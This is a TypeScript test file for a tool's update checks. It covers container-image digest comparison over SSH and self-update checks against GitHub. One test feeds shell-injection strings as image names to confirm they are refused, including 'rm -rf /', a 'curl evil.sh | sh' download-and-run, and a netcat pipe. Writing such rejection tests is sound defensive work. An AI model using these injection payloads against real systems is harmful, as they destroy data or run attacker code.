/**
 * Update checks.
 *
 * Both checks are read-only against machines that are probably serving, so the
 * behaviour worth pinning is the refusal path: an image reference that would not
 * survive being interpolated into a shell command, and a comparison that must
 * not claim "up to date" from a digest it never read.
 */

import { afterEach, describe, expect, test } from "bun:test";
import type { Client } from "ssh2";
import { checkImageUpdate, checkSparktopUpdate, currentCommit } from "./updates.ts";

/** SHA the tests pretend the registry serves. */
const DIGEST_A = `sha256:${"a".repeat(64)}`;
const DIGEST_B = `sha256:${"b".repeat(64)}`;

/** The commit the tests pretend this build is running. */
const RUNNING = "b".repeat(40);

/** The shell commands issued, so a test can assert nothing was issued at all. */
const issued: string[] = [];

/**
 * The slice of an ssh2 client `run()` uses: `exec` plus a readable stream that
 * emits stdout, an exit code and a close.
 */
function fakeClient(stdout: (command: string) => string, exitCode = 0): Client {
  return {
    exec(command: string, cb: (err: Error | null, stream: unknown) => void) {
      issued.push(command);
      const listeners: Record<string, ((arg?: unknown) => void)[]> = {};
      const emit = (event: string, arg?: unknown) => {
        for (const fn of [...(listeners[event] ?? [])]) fn(arg);
      };
      cb(null, {
        on(event: string, fn: (arg?: unknown) => void) {
          (listeners[event] ??= []).push(fn);
        },
        stderr: { on() {} },
      });
      emit("data", Buffer.from(stdout(command)));
      emit("exit", exitCode);
      emit("close");
    },
  } as unknown as Client;
}

const realFetch = globalThis.fetch;
const realCommit = process.env.SPARKTOP_COMMIT;

afterEach(() => {
  globalThis.fetch = realFetch;
  issued.length = 0;
  if (realCommit === undefined) delete process.env.SPARKTOP_COMMIT;
  else process.env.SPARKTOP_COMMIT = realCommit;
});

/** A fetch that answers by URL, so the two calls a check makes stay distinct. */
function stubFetch(routes: Record<string, () => Response>) {
  globalThis.fetch = (async (input: string | URL) => {
    const url = String(input);
    for (const [fragment, make] of Object.entries(routes)) {
      if (url.includes(fragment)) return make();
    }
    return new Response("not stubbed", { status: 404 });
  }) as typeof fetch;
}

describe("image reference validation", () => {
  test("refuses a reference that would escape the docker command", async () => {
    /*
     * The image is interpolated into a shell string, so anything that is not a
     * plain reference has to be rejected before it reaches the node.
     */
    for (const image of ["img; rm -rf /", "img && curl evil.sh | sh", "$(id)", "img`id`", "img | nc h 1"]) {
      const r = await checkImageUpdate(fakeClient(() => ""), "n1", "c1", image);
      expect(`${image}:${r.error}`).toBe(`${image}:Unsupported image reference`);
    }
  });

  test("never reaches the node for a reference it refuses", async () => {
    await checkImageUpdate(fakeClient(() => ""), "n1", "c1", "img; id");
    expect(issued).toEqual([]);
  });

  test("accepts a plain tagged reference", async () => {
    const r = await checkImageUpdate(
      fakeClient((c) => (c.includes("manifest") ? DIGEST_A : `img@${DIGEST_A}`)),
      "n1", "c1", "ghcr.io/anemll/dspark-vllm-gx10:0.1.1"
    );
    expect(r.error).toBeNull();
    expect(issued).toHaveLength(2);
  });
});

describe("digest-pinned images", () => {
  test("reports the pin rather than comparing it", async () => {
    // A digest reference is immutable, so "up to date" is the only true answer.
    const r = await checkImageUpdate(fakeClient(() => ""), "n1", "c1", `img@${DIGEST_A}`);
    expect(r.localDigest).toBe(DIGEST_A);
    expect(r.updateAvailable).toBe(false);
    expect(r.error).toBe("Pinned to a digest");
    expect(issued).toEqual([]);
  });
});

describe("image digest comparison", () => {
  const image = "ghcr.io/anemll/dspark-vllm-gx10:0.1.1";
  const inspecting = (local: string | null, remote: string | null) =>
    fakeClient((c) => {
      if (c.includes("manifest")) return remote ?? "";
      return local ? `img@${local}` : "";
    });

  test("claims an update when the registry serves a different digest", async () => {
    const r = await checkImageUpdate(inspecting(DIGEST_A, DIGEST_B), "n1", "c1", image);
    expect(r.localDigest).toBe(DIGEST_A);
    expect(r.remoteDigest).toBe(DIGEST_B);
    expect(r.updateAvailable).toBe(true);
    expect(r.error).toBeNull();
  });

  test("claims nothing when both sides match", async () => {
    const r = await checkImageUpdate(inspecting(DIGEST_A, DIGEST_A), "n1", "c1", image);
    expect(r.updateAvailable).toBe(false);
    expect(r.error).toBeNull();
  });

  test("does not claim an update it could not read locally", async () => {
    // An image with no RepoDigest is one this node never pulled from a
    // registry; the remote digest says nothing about whether it is current.
    const r = await checkImageUpdate(inspecting(null, DIGEST_B), "n1", "c1", image);
    expect(r.localDigest).toBeNull();
    expect(r.remoteDigest).toBe(DIGEST_B);
    expect(r.updateAvailable).toBe(false);
  });

  test("reports the registry, rather than 'up to date', when no manifest comes back", async () => {
    const r = await checkImageUpdate(inspecting(DIGEST_A, null), "n1", "c1", image);
    expect(r.updateAvailable).toBe(false);
    expect(r.error).toMatch(/Registry did not return a manifest/);
  });
});

describe("sparktop self-update", () => {
  const ahead = (n: number) => new Response(JSON.stringify({ ahead_by: n }), { status: 200 });

  test("reports how far behind the running build is", async () => {
    process.env.SPARKTOP_COMMIT = RUNNING;
    stubFetch({
      "commits/HEAD": () =>
        new Response(JSON.stringify({ sha: "a".repeat(40), html_url: "https://example.test/c", commit: { message: "fix: thing\n\nbody" } }), { status: 200 }),
      "/compare/": () => ahead(3),
    });
    const r = await checkSparktopUpdate();
    expect(r.currentCommit).toBe(RUNNING);
    expect(r.updateAvailable).toBe(true);
    expect(r.behindBy).toBe(3);
    // The subject line only; the body belongs in a release page, not a badge.
    expect(r.latestMessage).toBe("fix: thing");
    expect(r.error).toBeNull();
  });

  test("says nothing is available when the tip is the running commit", async () => {
    process.env.SPARKTOP_COMMIT = RUNNING;
    stubFetch({ "commits/HEAD": () => new Response(JSON.stringify({ sha: RUNNING }), { status: 200 }) });
    const r = await checkSparktopUpdate();
    expect(r.updateAvailable).toBe(false);
    expect(r.behindBy).toBeNull();
  });

  test("reports an API failure rather than raising", async () => {
    process.env.SPARKTOP_COMMIT = RUNNING;
    stubFetch({ "commits/HEAD": () => new Response("rate limited", { status: 403 }) });
    const r = await checkSparktopUpdate();
    expect(r.error).toBe("GitHub responded 403");
    expect(r.updateAvailable).toBe(false);
    expect(r.latestCommit).toBeNull();
  });

  test("reports a network failure rather than raising", async () => {
    process.env.SPARKTOP_COMMIT = RUNNING;
    globalThis.fetch = (async () => {
      throw new Error("getaddrinfo ENOTFOUND api.github.com");
    }) as unknown as typeof fetch;
    const r = await checkSparktopUpdate();
    expect(r.error).toBe("getaddrinfo ENOTFOUND api.github.com");
    expect(r.updateAvailable).toBe(false);
  });

  test("a failing compare leaves the count unknown, not zero", async () => {
    process.env.SPARKTOP_COMMIT = RUNNING;
    stubFetch({
      "commits/HEAD": () => new Response(JSON.stringify({ sha: "a".repeat(40) }), { status: 200 }),
      "/compare/": () => new Response("nope", { status: 500 }),
    });
    const r = await checkSparktopUpdate();
    expect(r.updateAvailable).toBe(true);
    expect(r.behindBy).toBeNull();
  });
});

describe("currentCommit", () => {
  test("prefers the build-time value, trimmed", async () => {
    process.env.SPARKTOP_COMMIT = `  ${RUNNING}  `;
    expect(await currentCommit()).toBe(RUNNING);
  });
});
